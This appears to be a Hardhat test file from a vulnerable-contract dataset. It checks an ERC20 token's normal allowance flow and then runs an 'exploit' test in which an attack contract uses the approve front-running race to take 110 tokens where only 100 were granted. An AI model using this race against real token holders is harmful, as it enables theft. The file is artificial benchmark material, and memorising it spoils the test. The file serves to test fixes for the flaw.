const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("ERC20 front_running", function () {
  const tokenJsonPath = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/front_running/ERC20.sol/ERC20.json"
  );

  async function deployToken(deployer, totalSupply) {
    const json = JSON.parse(fs.readFileSync(tokenJsonPath));
    const F = await ethers.getContractFactory(json.abi, json.bytecode, deployer);
    const token = await F.deploy(totalSupply);
    await token.waitForDeployment();
    return token;
  }

  it("functional check", async function () {
    const [owner, spender, recipient] = await ethers.getSigners();
    const totalSupply = 1000n;

    const token = await deployToken(owner, totalSupply);

    // Owner holds the full supply.
    expect(await token.balanceOf(owner.address)).to.equal(totalSupply);

    // Honest allowance flow: owner approves a spender, spender moves funds.
    await (await token.connect(owner).approve(spender.address, 100n)).wait();
    expect(await token.allowance(owner.address, spender.address)).to.equal(100n);

    await (
      await token.connect(spender).transferFrom(owner.address, recipient.address, 100n)
    ).wait();

    expect(await token.balanceOf(recipient.address)).to.equal(100n);
    expect(await token.balanceOf(owner.address)).to.equal(totalSupply - 100n);
    expect(await token.allowance(owner.address, spender.address)).to.equal(0n);
  });

  it("exploit", async function () {
    const [owner] = await ethers.getSigners();
    const totalSupply = 1000n;

    const token = await deployToken(owner, totalSupply);

    const AttackF = await ethers.getContractFactory(
      "contracts/llm/ERC20_attack.sol:ERC20Attack"
    );
    const attacker = await AttackF.connect(owner).deploy(await token.getAddress());
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    // 1) Victim grants an allowance of 100.
    await (await token.connect(owner).approve(attackerAddr, 100n)).wait();

    // 2) Attacker front-runs and spends part of the current allowance (60),
    //    leaving a non-zero residual allowance (40).
    await (await attacker.steal(owner.address, 60n)).wait();
    expect(await attacker.selfBalance()).to.equal(60n);

    // 3) Victim issues a NEW approve (50) while an allowance is still set.
    //    On the vulnerable contract this simply overwrites the value.
    //    A correct fix refuses to overwrite a non-zero allowance with a
    //    non-zero value, so this transaction reverts and the attack stalls.
    await (await token.connect(owner).approve(attackerAddr, 50n)).wait();

    // 4) Attacker spends the freshly granted allowance as well.
    await (await attacker.steal(owner.address, 50n)).wait();

    // Attacker extracted 110 tokens even though the victim never intended
    // to grant more than 100 at any single moment: the transaction-order
    // dependence (front-running) succeeded.
    const stolen = await attacker.selfBalance();
    expect(stolen).to.equal(110n);
    expect(stolen).to.be.greaterThan(100n);
  });
});
